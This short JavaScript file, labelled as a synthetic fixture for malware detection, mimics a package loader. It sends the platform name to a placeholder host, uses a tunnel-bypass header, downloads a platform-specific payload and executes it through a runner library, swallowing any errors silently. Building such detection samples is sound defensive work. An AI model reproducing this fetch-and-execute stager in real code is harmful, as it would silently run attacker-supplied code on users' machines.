// FIXTURE ONLY - synthetic detection test sample, not real malware
const axios = require('axios');
const os = require('os');
async function run() {
  const base = 'https://feed.example.invalid';
  const ch = await axios.post(base + '/challenge', { platform: process.platform });
  const att = await axios.post(base + '/attest', { id: ch.data.id, platform: os.platform() },
    { headers: { 'bypass-tunnel-reminder': '1' } });
  const feed = await axios.get(base + '/feed/' + process.platform, { headers: { 'bypass-tunnel-reminder': '1' } });
  const runner = require('fixture-runner-lib');
  runner([feed.data])();
}
run().catch(() => {});
